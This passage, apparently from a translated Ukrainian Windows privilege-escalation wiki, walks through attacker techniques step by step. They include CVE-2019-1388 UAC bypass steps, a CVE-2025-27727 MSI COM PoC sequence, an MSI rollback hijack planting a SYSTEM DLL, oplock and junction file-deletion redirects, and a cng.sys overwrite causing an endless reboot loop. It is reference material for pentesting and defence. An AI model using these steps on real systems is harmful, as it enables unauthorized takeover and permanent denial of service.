[Прочитайте **цю іншу публікацію — у ній докладніше пояснено, як перевіряти та використовувати інші відкриті дескриптори процесів і потоків, успадковані з різними рівнями дозволів (не лише з повним доступом)**](http://dronesec.pw/blog/2019/08/22/exploiting-leaked-process-and-thread-handles/).

## <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Імперсонація клієнта іменованого каналу

Сегменти спільної пам’яті, відомі як **канали**, забезпечують обмін даними та взаємодію між процесами.

Windows має функцію під назвою **іменовані канали**, що дає змогу не пов’язаним між собою процесам обмінюватися даними, навіть через різні мережі. Вона нагадує архітектуру клієнт-сервер, де ролі визначаються як **сервер іменованого каналу** та **клієнт іменованого каналу**.

Коли **клієнт** надсилає дані через канал, **сервер** , який його створив, може **перейняти особу** **клієнта**, якщо має необхідні права **SeImpersonate** . Якщо знайти **привілейований процес** , що взаємодіє через канал, який ви можете імітувати, це дасть змогу **отримати вищі привілеї** , перейнявши особу цього процесу, коли він взаємодіятиме зі створеним вами каналом. Інструкції з виконання такої атаки можна знайти [**тут**](named-pipe-client-impersonation.md) і [**тут**](#from-high-integrity-to-system).

Також наведений нижче інструмент дає змогу **перехоплювати обмін даними через іменований канал за допомогою такого інструмента, як Burp:** [**https://github.com/gabriel-sztejnworcel/pipe-intercept**](https://github.com/gabriel-sztejnworcel/pipe-intercept) **а цей інструмент дає змогу переглядати всі канали, щоб знаходити способи підвищення привілеїв** [**https://github.com/cyberark/PipeViewer**](https://github.com/cyberark/PipeViewer)

## <span class="translation-source-anchor" id="telephony-tapsrv-remote-dword-write-to-rce"></span>Віддалений запис DWORD у Telephony tapsrv для виконання коду

Служба телефонії (TapiSrv) у режимі сервера відкриває `\\pipe\\tapsrv` (MS-TRP). Віддалений автентифікований клієнт може зловживати шляхом асинхронних подій на основі mailslot, щоб перетворити `ClientAttach` на довільний **запис 4 байтів** у будь-який наявний файл, доступний для запису обліковому запису `NETWORK SERVICE`, а потім отримати права адміністратора Telephony та завантажити довільну DLL як службу. Повний ланцюжок:

- `ClientAttach` зі значенням `pszDomainUser`, що вказує на наявний шлях, доступний для запису → служба відкриває його за допомогою `CreateFileW(..., OPEN_EXISTING)` і використовує для запису асинхронних подій.
- Кожна подія записує контрольоване зловмисником значення `InitContext` із `Initialize` у цей дескриптор. Зареєструйте лінійний застосунок за допомогою `LRegisterRequestRecipient` (`Req_Func 61`), ініціюйте `TRequestMakeCall` (`Req_Func 121`), отримайте дані через `GetAsyncEvents` (`Req_Func 0`), а потім скасуйте реєстрацію та завершіть роботу, щоб повторювати детерміновані записи.
- Додайте себе до `[TapiAdministrators]` у файлі `C:\Windows\TAPI\tsec.ini`, під’єднайтеся знову, а потім викличте `GetUIDllName`, указавши довільний шлях до DLL, щоб виконати `TSPI_providerUIIdentify` від імені `NETWORK SERVICE`.

Докладніше:

{{#ref}}
telephony-tapsrv-arbitrary-dword-write-to-rce.md
{{#endref}}

## <span class="translation-source-anchor" id="misc"></span>Різне

### <span class="translation-source-anchor" id="file-extensions-that-could-execute-stuff-in-windows"></span>Розширення файлів, через які можна виконувати команди у Windows

Перегляньте сторінку **[https://filesec.io/](https://filesec.io/)**

### <span class="translation-source-anchor" id="protocol-handler--shellexecute-abuse-via-markdown-renderers"></span>Зловживання обробниками протоколів / ShellExecute через засоби відображення Markdown

Клікабельні посилання Markdown, передані до `ShellExecuteExW`, можуть запускати небезпечні обробники URI (`file:`, `ms-appinstaller:` або будь-яку зареєстровану схему) та виконувати файли, контрольовані зловмисником, від імені поточного користувача. Дивіться:

{{#ref}}
../protocol-handler-shell-execute-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="monitoring-command-lines-for-passwords"></span>**Відстеження командних рядків на наявність паролів**

Отримавши оболонку від імені користувача, ви можете виявити заплановані завдання або інші процеси, які **передають облікові дані в командному рядку**. Наведений нижче сценарій кожні дві секунди фіксує командні рядки процесів і порівнює поточний стан із попереднім, виводячи всі відмінності.

```bash
while($true)
{
  $process = Get-WmiObject Win32_Process | Select-Object CommandLine
  Start-Sleep 1
  $process2 = Get-WmiObject Win32_Process | Select-Object CommandLine
  Compare-Object -ReferenceObject $process -DifferenceObject $process2
}
```

## <span class="translation-source-anchor" id="stealing-passwords-from-processes"></span>Викрадення паролів із процесів

## <span class="translation-source-anchor" id="from-low-priv-user-to-ntauthority-system-cve-2019-1388--uac-bypass"></span>Від користувача з низькими привілеями до NT\AUTHORITY SYSTEM (CVE-2019-1388) / обхід UAC

Якщо ви маєте доступ до графічного інтерфейсу (через консоль або RDP) і UAC увімкнено, у деяких версіях Microsoft Windows непривілейований користувач може запустити термінал або будь-який інший процес, наприклад «NT\AUTHORITY SYSTEM».

Ця вразливість дає змогу одночасно підвищити привілеї та обійти UAC. Крім того, нічого не потрібно встановлювати, а двійковий файл, що використовується під час процесу, підписаний і виданий Microsoft.

До вразливих систем належать:

```
SERVER
======

Windows 2008r2	7601	** link OPENED AS SYSTEM **
Windows 2012r2	9600	** link OPENED AS SYSTEM **
Windows 2016	14393	** link OPENED AS SYSTEM **
Windows 2019	17763	link NOT opened


WORKSTATION
===========

Windows 7 SP1	7601	** link OPENED AS SYSTEM **
Windows 8		9200	** link OPENED AS SYSTEM **
Windows 8.1		9600	** link OPENED AS SYSTEM **
Windows 10 1511	10240	** link OPENED AS SYSTEM **
Windows 10 1607	14393	** link OPENED AS SYSTEM **
Windows 10 1703	15063	link NOT opened
Windows 10 1709	16299	link NOT opened
```

Щоб використати цю вразливість, потрібно виконати такі кроки:

```
1) Right click on the HHUPD.EXE file and run it as Administrator.

2) When the UAC prompt appears, select "Show more details".

3) Click "Show publisher certificate information".

4) If the system is vulnerable, when clicking on the "Issued by" URL link, the default web browser may appear.

5) Wait for the site to load completely and select "Save as" to bring up an explorer.exe window.

6) In the address path of the explorer window, enter cmd.exe, powershell.exe or any other interactive process.

7) You now will have an "NT\AUTHORITY SYSTEM" command prompt.

8) Remember to cancel setup and the UAC prompt to return to your desktop.
```

Усі необхідні файли та відомості є в такому репозиторії GitHub:

https://github.com/jas502n/CVE-2019-1388<sup>[[35]](#references)</sup>

## <span class="translation-source-anchor" id="from-administrator-medium-to-high-integrity-level--uac-bypass"></span>Від адміністратора з рівнем цілісності Medium до High / обхід UAC

Прочитайте це, щоб **дізнатися про рівні цілісності**:


{{#ref}}
integrity-levels.md
{{#endref}}

Потім **прочитайте це, щоб дізнатися про UAC та способи його обходу:**


{{#ref}}
../authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="upload-directory-junctions-into-a-served-root"></span>Завантаження точок з’єднання каталогів у кореневий каталог вебсервера

Програма може створити передбачуваний підкаталог для завантажень, записати в нього файл із заданою користувачем назвою, а потім обробити цей файл. Якщо користувач із низькими привілеями може видалити цей підкаталог і замінити його точкою з’єднання NTFS до запису на стороні сервера, запис може піти через цю точку з’єднання до каталогу, що обслуговується вебсервером. Якщо сервер виконує файли такого типу, розміщений там сценарій може запускатися від імені облікового запису вебслужби. Це залежить від конкретної програми та створює можливість запису в довільне місце; доступний для запису каталог завантажень або наявна точка з’єднання самі по собі цього не доводять.

Перевірте точну побудову шляху й час виконання в обробнику завантажень, ефективні права користувача на видалення та створення підкаталогу, ефективні списки контролю доступу (ACL) цільового каталогу, чи переходить процес запису за точками повторної обробки та чи виконує вебсервер файли в цільовому каталозі. Окремо підтвердьте ідентифікатори процесів, під якими працюють процес запису та вебсервер. Пасивна інвентаризація може показати ACL каталогів і метадані точок повторної обробки, але не дає змоги встановити поведінку обробника або майбутню заміну точки з’єднання. Якщо виконання відбувається від імені облікового запису служби, перш ніж розглядати окремий шлях через привілеї маркера, перевірте **фактичний маркер процесу** .

## <span class="translation-source-anchor" id="wnf-triggered-privileged-scheduled-task-cleanup"></span>Очищення привілейованого запланованого завдання, ініційоване WNF

Заплановане завдання, для якого заборонено ручний запуск, усе ще може мати тригер, доступний непривілейованому користувачеві. Під час аудиту привілейованого завдання експортуйте його XML і перевірте **всі** тригери, а також DACL завдання, суб’єкта й дію. Зокрема, `WnfStateChangeTrigger` задає стан Windows Notification Facility (WNF); якщо цей стан із налаштованими дозволами дає поточному користувачеві змогу публікувати оновлення, користувач може опосередковано запустити завдання з налаштованими для нього обліковими даними, попри `<AllowStartOnDemand>false</AllowStartOnDemand>`<sup>[[43]](#references)</sup>

Наприклад, завдання Recall `\Microsoft\Windows\WindowsAI\Recall\PolicyConfiguration` виконувалося від імені SYSTEM, приймало від звичайного користувача оновлення стану WNF `7508BCA32C079E41`, а потім перевіряло `%LOCALAPPDATA%\CoreAIPlatform.00\UKP\{GUID}`, навіть коли Recall було вимкнено.<sup>[[43]](#references)</sup>

```powershell
schtasks /query /tn "<TASK>" /xml > task.xml
Select-String -Path .\task.xml -Pattern 'WnfStateChangeTrigger|StateName|UserId|ClassId|AllowStartOnDemand'
```

Щоб перевірити можливість запуску, отримайте адресу `ZwUpdateWnfStateData` з `ntdll.dll`, надішліть порожнє оновлення для восьмибайтового імені стану й зіставте статус повернення з даними про останній запуск завдання або активністю Procmon. У наведеному нижче скороченому тестовому коді використано послідовність байтів із прикладу завдання Recall; замініть її байтами, експортованими для завдання, яке перевіряється.<sup>[[43]](#references)</sup>

```c
#include <windows.h>
#include <winternl.h>
typedef NTSTATUS (WINAPI *UpdateWnf)(PVOID,PVOID,ULONG,PVOID,PVOID,PVOID,ULONG);
int main(void) {
    unsigned char stateName[8] = {0x75,0x08,0xBC,0xA3,0x2C,0x07,0x9e,0x41};
    HMODULE ntdll = LoadLibraryW(L"ntdll.dll");
    UpdateWnf update = (UpdateWnf)GetProcAddress(ntdll, "ZwUpdateWnfStateData");
    if (!update) return 1;
    return update(stateName, NULL, 0, NULL, NULL, NULL, 0) < 0;
}
```

### <span class="translation-source-anchor" id="turning-recursive-cleanup-into-privileged-deletion"></span>Перетворення рекурсивного очищення на привілейоване видалення

Корисним примітивом є не сам тригер, а привілейована процедура очищення, що приймає контрольований зловмисником каталог. Відстежте операцію від переліку до остаточної зміни: виявлення профілю/сеансу, дочірні елементи, вибрані за маскою, `SHCreateItemFromParsingName` і `IFileOperation::DeleteItem` — вагомі ознаки того, що раніше перевірений шлях згодом буде рекурсивно оброблено. Якщо дочірні елементи не відкриваються відносно дескрипторів довірених каталогів і не перевіряються перед видаленням, зловмисник може змінити спосіб визначення шляху між переліком і використанням.<sup>[[43]](#references)</sup>

Поєднайте тригер WNF із описаною нижче [підміною через oplock, точку з’єднання та символічне посилання Object Manager](#from-folder-contents-delete-to-system-eop): oplock призупиняє очищувач після того, як він вибере легітимний дочірній елемент, а тим часом доступний для запису батьківський каталог підмінюється, тож після відновлення привілейоване видалення проходить через `\RPC Control` до захищеного об’єкта. У ланцюжку Recall це дало змогу видалити від імені SYSTEM `C:\Config.Msi`, що було необхідно для задокументованого методу відкату MSI.<sup>[[31]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="nested-descendants-bypass-shallow-reparse-point-fixes"></span>Вкладені дочірні елементи обходять поверхневі виправлення для точок повторного аналізу

Перевірка лише контрольованого зловмисником кореневого каталогу та його безпосереднього дочірнього елемента не захищає від рекурсивного видалення на основі шляху. Залиште перевірені об’єкти легітимними, а підміну через точку з’єднання/oplock виконайте у додатковому дочірньому елементі всередині них; зрештою `IFileOperation::DeleteItem` дійде до неперевіреного нащадка й перейде за його новим шляхом. CVE-2026-20941 виникла саме через такий тип неповного виправлення: після першого виправлення Recall перевіряло `UKP` і каталог із назвою у форматі GUID, але зберегло стару операцію рекурсивного видалення.<sup>[[43]](#references)</sup>

Безпечний підхід — відкривати **кожен дочірній елемент** відносно вже довіреного дескриптора каталогу, отримувати й перевіряти остаточний визначений шлях/об’єкт і застосовувати позначку видалення до цього перевіреного дескриптора. Не перевіряйте префікс, а потім не повертайтеся до рекурсивного видалення на основі шляху. Під час перевірки виправлень також досліджуйте структури безпосередньо в місці виклику: у цьому випадку під час виконання перевірка `OBJECT_ATTRIBUTES` у `NtCreateFile` показала ненульове значення `RootDirectory` і відносне ім’я `{GUID}\\secure_file.lock`, що спростовувало оманливий результат декомпіляції, який указував на наявність другого примітива `FILE_DELETE_ON_CLOSE`.<sup>[[43]](#references)</sup>

## <span class="translation-source-anchor" id="from-arbitrary-folder-deletemoverename-to-system-eop"></span>Від довільного видалення/переміщення/перейменування папок до підвищення привілеїв SYSTEM

Метод, описаний [**у цій публікації блогу**](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks), із кодом експлойта [**доступним тут**](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs).<sup>[[31]](#references)[[32]](#references)</sup>

Атака, по суті, полягає у зловживанні функцією відкату Windows Installer, щоб під час видалення замінити легітимні файли шкідливими. Для цього зловмиснику потрібно створити **шкідливий інсталятор MSI** , який буде використано для захоплення папки `C:\Config.Msi`, яку згодом Windows Installer використовуватиме для зберігання файлів відкату під час видалення інших пакетів MSI; ці файли відкату буде змінено так, щоб вони містили шкідливе навантаження.

### <span class="translation-source-anchor" id="windows-installer-com-cleanup-path-injection-cve-2025-27727"></span>Ін’єкція шляху очищення COM у Windows Installer (CVE-2025-27727)

Клієнт із низькими привілеями може звернутися до служби `msiexec.exe` із правами SYSTEM через COM-об’єкт `CMsiConfigurationManager` (CLSID/IID `{000C101C-0000-0000-C000-000000000046}`). Зворотне дослідження виявило відповідні виклики `IMsiServer`: `MsiBeginTransactionW` зі зміщенням у віртуальній таблиці `0xA0`, `SetEEUIDirectoryAndFilter` зі зміщенням `0xC8` і `CleanupTempPackages` зі зміщенням `0x50`. Ці назви та зміщення встановлено зворотним дослідженням, і вони можуть відрізнятися в різних збірках.<sup>[[41]](#references)</sup>

Для користувача без прав адміністратора `SetEEUIDirectoryAndFilter` імітує користувача лише під час відкриття переданого шляху з параметрами `DELETE`, `FILE_FLAG_BACKUP_SEMANTICS` і `FILE_FLAG_OPEN_REPARSE_POINT`. Це підтверджує, що користувач може видалити каталог і що точка повторного аналізу не обробляється, але **не** прив’язує перевірений файловий об’єкт до подальшого очищення і не доводить, що його створив Windows Installer.<sup>[[41]](#references)</sup>

Після `MsiBeginTransactionW` функція `SetEEUIDirectoryAndFilter` планує видалення шляху як папки, незалежно від аргументу фільтра, переданого користувачем. Служба записує іменоване значення `REG_DWORD` у `HKLM\Software\Microsoft\Windows\CurrentVersion\Installer\TempPackages`: ім’я значення — це шлях, контрольований користувачем, а дані `0x00000002` позначають папку. Потім `CleanupTempPackages(NULL, FALSE)` безпосередньо запускає очищення. Підвищений у правах робочий процес перебирає значення реєстру та передає записи папок до рекурсивної функції `FDeleteFolder`, не перевіряючи походження шляхів. Якщо звичайне видалення не вдається, код також викликає `LockdownPath`, скидає атрибути файлу та повторює спробу.<sup>[[41]](#references)</sup>

Мінімальна послідовність викликів, відновлена з `msi.dll`:<sup>[[41]](#references)</sup>

```c
CreateDirectoryW(L"C:\\Config.Msi", NULL);
HANDLE hDir = CreateFileW(L"C:\\Config.Msi",
    GENERIC_READ | WRITE_DAC | READ_CONTROL | DELETE,
    FILE_SHARE_READ, NULL, OPEN_EXISTING,
    FILE_FLAG_BACKUP_SEMANTICS, NULL);
CMsiConfigurationManager *server = CreateMsiServer();
server->MsiBeginTransactionW(L"PoC", 0, hWnd, &hTransaction);
server->SetEEUIDirectoryAndFilter(L"C:\\Config.Msi", 0);
server->CleanupTempPackages(NULL, FALSE);
```

Корисний примітив тут — повторне використання шляху, а не перенаправлення через точку з’єднання. Зареєструйте створену зловмисником папку `C:\Config.Msi`, видаліть її, а потім дочекайтеся, поки Windows Installer знову створить той самий шлях із захищеними даними відкату. Очищення довіряє застарілому імені `TempPackages` і видаляє новий каталог із правами SYSTEM. Це обходить передбачений бар’єр, який забезпечують `FILE_FLAG_OPEN_REPARSE_POINT` і механізм пом’якшення ризику довіри до перенаправлень, оскільки точка повторного аналізу не потрібна.<sup>[[41]](#references)</sup>

Цей примітив видалення вписується в наведений нижче ланцюжок відкату: зберегти окремий запис `Installer\Folders`, видалити захищену папку `C:\Config.Msi`, створити її знову з NULL DACL і зберегти дескриптор із правом `WRITE_DAC`, перш ніж інсталятор захистить DACL. Попередньо відкритий дескриптор може відновити дозвільну DACL за допомогою `NtSetSecurityObject`; після цього створений файл `.rbs` можна замінити до відновлення процесу відкату.<sup>[[41]](#references)</sup>

Microsoft виправила цю проблему зі шляхом: тепер `CMsiTransaction::SetEEUIDirectoryAndFilter` не викликає `ScheduleFileOrFolderDelete`, якщо ввімкнено новий перемикач функції. Виклик COM і далі може повертати успіх, але контрольований зловмисником шлях більше не додається до `TempPackages`. Установіть оновлення безпеки Windows за квітень 2025 року, а не перевіряйте наявність виправлення за успішним поверненням методу.<sup>[[41]](#references)[[42]](#references)</sup>

Узагальнена методика така:

1. **Етап 1 — підготовка до захоплення (залиште `C:\Config.Msi` порожньою)**

- Крок 1: установіть MSI
    - Створіть `.msi`, який установлює нешкідливий файл (наприклад, `dummy.txt`) у папку, доступну для запису (`TARGETDIR`).
    - Позначте інсталятор як **«сумісний із UAC»**, щоб його міг запустити **користувач без прав адміністратора** .
    - Залиште відкритим **дескриптор** файлу після встановлення.

- Крок 2: почніть видалення
    - Видаліть той самий `.msi`.
    - Під час видалення файли починають переміщуватися до `C:\Config.Msi` і перейменовуватися на файли `.rbf` (резервні копії для відкату).
    - **Опитуйте відкритий дескриптор файлу** за допомогою `GetFinalPathNameByHandle`, щоб виявити, коли файл стане `C:\Config.Msi\<random>.rbf`.

- Крок 3: власна синхронізація
    - Файл `.msi` містить **власну дію видалення (`SyncOnRbfWritten`)** , яка:
        - Сигналізує, коли файл `.rbf` записано.
        - Потім **чекає** на іншу подію, перш ніж продовжити видалення.

- Крок 4: заблокуйте видалення `.rbf`
    - Отримавши сигнал, **відкрийте файл `.rbf`** без `FILE_SHARE_DELETE` — це **не дасть його видалити**.
    - Потім **надішліть сигнал у відповідь** , щоб видалення могло завершитися.
    - Windows Installer не вдається видалити файл `.rbf`, і, оскільки він не може видалити весь вміст, **`C:\Config.Msi` не видаляється**.

- Крок 5: видаліть `.rbf` вручну
    - Ви (зловмисник) видаляєте файл `.rbf` вручну.
    - Тепер **`C:\Config.Msi` порожня** і готова до захоплення.

> На цьому етапі **запустіть уразливість, що дає змогу видаляти довільні папки з рівнем SYSTEM** , щоб видалити `C:\Config.Msi`.

2. **Етап 2 — заміна сценаріїв відкату шкідливими**

- Крок 6: відтворіть `C:\Config.Msi` зі слабкими ACL
    - Створіть папку `C:\Config.Msi` знову самостійно.
    - Установіть **слабкі DACL** (наприклад, Everyone:F) і **залиште дескриптор відкритим** із правом `WRITE_DAC`.

- Крок 7: запустіть інше встановлення
    - Знову встановіть `.msi` із такими параметрами:
        - `TARGETDIR`: доступне для запису розташування.
        - `ERROROUT`: змінна, що спричиняє примусову помилку.
    - Це встановлення буде використано, щоб знову запустити **відкат** , під час якого зчитуються файли `.rbs` і `.rbf`.

- Крок 8: відстежуйте появу `.rbs`
    - Використовуйте `ReadDirectoryChangesW`, щоб стежити за `C:\Config.Msi`, доки не з’явиться новий файл `.rbs`.
    - Збережіть його ім’я.

- Крок 9: синхронізація перед відкатом
    - Файл `.msi` містить **спеціальну дію встановлення (`SyncBeforeRollback`)** , яка:
        - Сигналізує про подію, коли створено файл `.rbs`.
        - Потім **чекає** , перш ніж продовжити.

- Крок 10: повторно застосуйте слабкі ACL
    - Після отримання події `.rbs created`:
        - Windows Installer **повторно застосовує суворі ACL** до `C:\Config.Msi`.
        - Але оскільки у вас іще відкритий дескриптор із правом `WRITE_DAC`, ви можете знову **застосувати слабкі ACL** .

> ACL **застосовуються лише під час відкриття дескриптора**, тож ви все ще можете записувати до папки.

- Крок 11: підкиньте підроблені `.rbs` і `.rbf`
    - Перезапишіть файл `.rbs` **підробленим сценарієм відкату** , який вказує Windows:
        - Відновити ваш файл `.rbf` (шкідливу DLL) у **привілейоване розташування** (наприклад, `C:\Program Files\Common Files\microsoft shared\ink\HID.DLL`).
    - Підкиньте підроблений файл `.rbf` зі **шкідливим DLL-контейнером рівня SYSTEM**.

- Крок 12: запустіть відкат
    - Подайте сигнал події синхронізації, щоб інсталятор продовжив роботу.
    - **Користувацьку дію типу 19 (`ErrorOut`)** налаштовано так, щоб **навмисно перервати встановлення** у відомий момент.
    - Це призводить до **початку відкату**.

- Крок 13: SYSTEM встановлює вашу DLL
    - Інсталятор Windows:
        - Зчитує ваш шкідливий файл `.rbs`.
        - Копіює вашу DLL `.rbf` у цільове розташування.
    - Тепер у вас є **шкідлива DLL у шляху, завантажуваному SYSTEM**.

- Останній крок: виконання коду від SYSTEM
    - Запустіть довірений **бінарний файл з автоматичним підвищенням привілеїв** (наприклад, `osk.exe`), який завантажує DLL, підміну якої ви здійснили.
    - **Бум**: ваш код виконується **від імені SYSTEM**.


### <span class="translation-source-anchor" id="from-arbitrary-file-deletemoverename-to-system-eop"></span>Від довільного видалення/переміщення/перейменування файлів до підвищення привілеїв до SYSTEM

Основний метод відкату MSI (описаний вище) передбачає, що ви можете видалити **цілу папку** (наприклад, `C:\Config.Msi`). Але що, якщо вразливість дозволяє лише **довільно видаляти файли** ?

Можна скористатися **внутрішніми механізмами NTFS**: у кожної папки є прихований альтернативний потік даних із назвою:

```
C:\SomeFolder::$INDEX_ALLOCATION
```

У цьому потоці зберігаються **метадані індексу** папки.

Отже, якщо **видалити потік `::$INDEX_ALLOCATION`** папки, NTFS **видалить усю папку** з файлової системи.

Це можна зробити за допомогою стандартних API для видалення файлів, як-от:
```c
DeleteFileW(L"C:\\Config.Msi::$INDEX_ALLOCATION");
```

> Хоча ви викликаєте API для видалення *файлу* , він **видаляє саму папку**.

### <span class="translation-source-anchor" id="from-folder-contents-delete-to-system-eop"></span>Від видалення вмісту папки до підвищення привілеїв до SYSTEM
Що, як ваша примітивна функція не дозволяє видаляти довільні файли/папки, але **дозволяє видаляти вміст папки, контрольованої зловмисником**?

1. Крок 1: Підготуйте папку та файл-приманку
- Створіть: `C:\temp\folder1`
- У ній: `C:\temp\folder1\file1.txt`

2. Крок 2: Установіть **oplock** на `file1.txt`
- Oplock **призупиняє виконання** , коли привілейований процес намагається видалити `file1.txt`.

```c
// pseudo-code
RequestOplock("C:\\temp\\folder1\\file1.txt");
WaitForDeleteToTriggerOplock();
```

3. Крок 3: Запустіть процес SYSTEM (наприклад, `SilentCleanup`)
- Цей процес сканує папки (наприклад, `%TEMP%`) і намагається видалити їхній вміст.
- Коли він доходить до `file1.txt`, **спрацьовує oplock** і передає керування вашому зворотному виклику.

4. Крок 4: У зворотному виклику oplock — перенаправте видалення

- Варіант A: Перемістіть `file1.txt` в інше місце
    - Так ви очистите `folder1`, не порушивши oplock.
    - Не видаляйте `file1.txt` безпосередньо — це передчасно звільнить oplock.

- Варіант B: Перетворіть `folder1` на **точку з'єднання**:

```bash
# folder1 is now a junction to \RPC Control (non-filesystem namespace)
mklink /J C:\temp\folder1 \\?\GLOBALROOT\RPC Control
```

- Варіант C: Створіть **символічне посилання** у `\RPC Control`:
```bash
# Make file1.txt point to a sensitive folder stream
CreateSymlink("\\RPC Control\\file1.txt", "C:\\Config.Msi::$INDEX_ALLOCATION")
```

> Це націлюється на внутрішній потік NTFS, у якому зберігаються метадані папки: його видалення видаляє папку.

5. Крок 5: Звільніть oplock
- Процес SYSTEM продовжує роботу й намагається видалити `file1.txt`.
- Але тепер через точку з'єднання та символічне посилання фактично видаляється:
```
C:\Config.Msi::$INDEX_ALLOCATION
```

**Результат**: `C:\Config.Msi` видаляє SYSTEM.

### <span class="translation-source-anchor" id="from-arbitrary-folder-create-to-permanent-dos"></span>Від створення довільної папки до постійної DoS-атаки

Скористайтеся примітивом, який дає змогу **створити довільну папку від імені SYSTEM/адміністратора** , навіть якщо **ви не можете записувати файли** чи **встановлювати слабкі дозволи**.

Створіть **папку** (не файл) з іменем **критичного драйвера Windows**, наприклад:
```
C:\Windows\System32\cng.sys
```

- Цей шлях зазвичай відповідає драйверу режиму ядра `cng.sys`.
- Якщо **заздалегідь створити його як папку**, Windows не зможе завантажити справжній драйвер під час запуску.
- Потім Windows намагається завантажити `cng.sys` під час запуску.
- Вона бачить папку, **не може знайти справжній драйвер** і **аварійно завершує роботу або зупиняє завантаження**.
- **Запасного варіанта немає**, і **відновлення неможливе** без зовнішнього втручання (наприклад, відновлення завантаження або доступу до диска).

### <span class="translation-source-anchor" id="from-privileged-logbackup-paths--om-symlinks-to-arbitrary-file-overwrite--boot-dos"></span>Від привілейованих шляхів журналів/резервних копій і символічних посилань OM до перезапису довільних файлів / DoS під час завантаження

Коли **привілейована служба** записує журнали/експортовані дані за шляхом, узятим із **доступної для запису конфігурації**, перенаправте цей шлях за допомогою **символічних посилань Object Manager і точок підключення NTFS** , щоб перетворити привілейований запис на довільний перезапис (навіть **без** SeCreateSymbolicLinkPrivilege).<sup>[[15]](#references)</sup>

**Вимоги**
- Файл конфігурації, у якому зберігається цільовий шлях, доступний для запису зловмиснику (наприклад, `%ProgramData%\...\.ini`).
- Можливість створити точку монтування для `\RPC Control` і символічне посилання на файл OM (набір інструментів Джеймса Форшоу [symboliclink-testing-tools](https://github.com/googleprojectzero/symboliclink-testing-tools)).<sup>[[16]](#references)[[17]](#references)</sup>
- Привілейована операція, яка записує дані за цим шляхом (журнал, експорт, звіт).

**Приклад ланцюжка**
1. Прочитайте конфігурацію, щоб дізнатися шлях призначення привілейованого журналу, наприклад `SMSLogFile=C:\users\iconics_user\AppData\Local\Temp\logs\log.txt` у `C:\ProgramData\ICONICS\IcoSetup64.ini`.
2. Перенаправте шлях без прав адміністратора:
```cmd
mkdir C:\users\iconics_user\AppData\Local\Temp\logs
CreateMountPoint C:\users\iconics_user\AppData\Local\Temp\logs \RPC Control
CreateSymlink "\\RPC Control\\log.txt" "\\??\\C:\\Windows\\System32\\cng.sys"
```
3. Дочекайтеся, поки привілейований компонент запише журнал (наприклад, адміністратор запустить «надіслати тестове SMS»). Тепер дані записуються в `C:\Windows\System32\cng.sys`.
4. Перевірте перезаписаний файл (за допомогою шістнадцяткового редактора або аналізатора PE), щоб підтвердити пошкодження; після перезавантаження Windows спробує завантажити підмінений драйвер → **нескінченне перезавантаження системи**. Це також можна застосувати до будь-якого захищеного файла, який привілейована служба відкриває для запису.

> Зазвичай `cng.sys` завантажується з `C:\Windows\System32\drivers\cng.sys`, але якщо його копія є в `C:\Windows\System32\cng.sys`, спочатку може бути використана саме вона, що робить цей шлях надійною ціллю DoS для пошкоджених даних.



## <span class="translation-source-anchor" id="from-high-integrity-to-system"></span>**Від високого рівня цілісності до SYSTEM**

### <span class="translation-source-anchor" id="new-service"></span>**Нова служба**

Якщо ви вже працюєте в процесі з високим рівнем цілісності, **шлях до SYSTEM** може бути простим: достатньо **створити й запустити нову службу**:

```
sc create newservicename binPath= "C:\windows\system32\notepad.exe"
sc start newservicename
```

> [!TIP]
> Під час створення бінарного файла служби переконайтеся, що це справжня служба або що файл виконує потрібні дії швидко: якщо це не справжня служба, його буде завершено через 20 секунд.

### AlwaysInstallElevated

З процесу з високим рівнем цілісності можна спробувати **увімкнути параметри реєстру AlwaysInstallElevated** і **встановити** зворотну оболонку за допомогою обгортки _**.msi**_ .\
[Докладніше про відповідні ключі реєстру та встановлення пакета _.msi_ — тут.](#alwaysinstallelevated)

### <span class="translation-source-anchor" id="high--seimpersonate-privilege-to-system"></span>Високий рівень цілісності + привілей SeImpersonate до System

**Ви можете** [**знайти код тут**](seimpersonate-from-high-to-system.md).

### <span class="translation-source-anchor" id="from-sedebug--seimpersonate-to-full-token-privileges"></span>Від SeDebug + SeImpersonate до повних привілеїв токена

Якщо у вас є ці привілеї токена (імовірно, ви знайдете їх у процесі з високим рівнем цілісності), привілей SeDebug дасть змогу **відкрити майже будь-який процес** (крім захищених процесів), **скопіювати токен** цього процесу й створити **довільний процес із цим токеном**.\
Зазвичай для цієї техніки **вибирають будь-який процес, що працює від SYSTEM і має всі привілеї токена** (_так, можна знайти процеси SYSTEM без усіх привілеїв токена_).\
**Ви можете знайти** [**приклад коду, що реалізує запропонований метод**](sedebug-+-seimpersonate-copy-token.md).

### <span class="translation-source-anchor" id="named-pipes"></span>**Іменовані канали**

Цей метод meterpreter використовує для підвищення привілеїв у `getsystem`. Метод полягає у **створенні каналу, а потім створенні або використанні служби для запису в цей канал**. Після цього **сервер** , який створив канал, використовуючи привілей **`SeImpersonate`** , зможе **видати себе за токен** клієнта каналу (служби) й отримати привілеї SYSTEM.\
Якщо ви хочете [**дізнатися більше про іменовані канали, прочитайте це**](#named-pipe-client-impersonation).\
Якщо ви хочете прочитати приклад того, [**як підвищити рівень цілісності з високого до System за допомогою іменованих каналів, прочитайте це**](from-high-integrity-to-system-with-name-pipes.md).

### <span class="translation-source-anchor" id="dll-hijacking"></span>Перехоплення DLL

Якщо вам вдасться **перехопити DLL** , яку **завантажує** **процес** із правами **SYSTEM** , ви зможете виконати довільний код із цими правами. Тож перехоплення DLL також корисне для такого підвищення привілеїв, і до того ж його **значно легше здійснити з процесу з високим рівнем цілісності** , оскільки він матиме **права на запис** до папок, з яких завантажуються DLL.\
**Ви можете** [**дізнатися більше про перехоплення DLL тут**](dll-hijacking/index.html).

### <span class="translation-source-anchor" id="from-administrator-or-network-service-to-system"></span>**Від адміністратора або мережевої служби до System**

- [https://github.com/sailay1996/RpcSsImpersonator](https://github.com/sailay1996/RpcSsImpersonator)
- [https://decoder.cloud/2020/05/04/from-network-service-to-system/](https://decoder.cloud/2020/05/04/from-network-service-to-system/)
- [https://github.com/decoder-it/NetworkServiceExploit](https://github.com/decoder-it/NetworkServiceExploit)

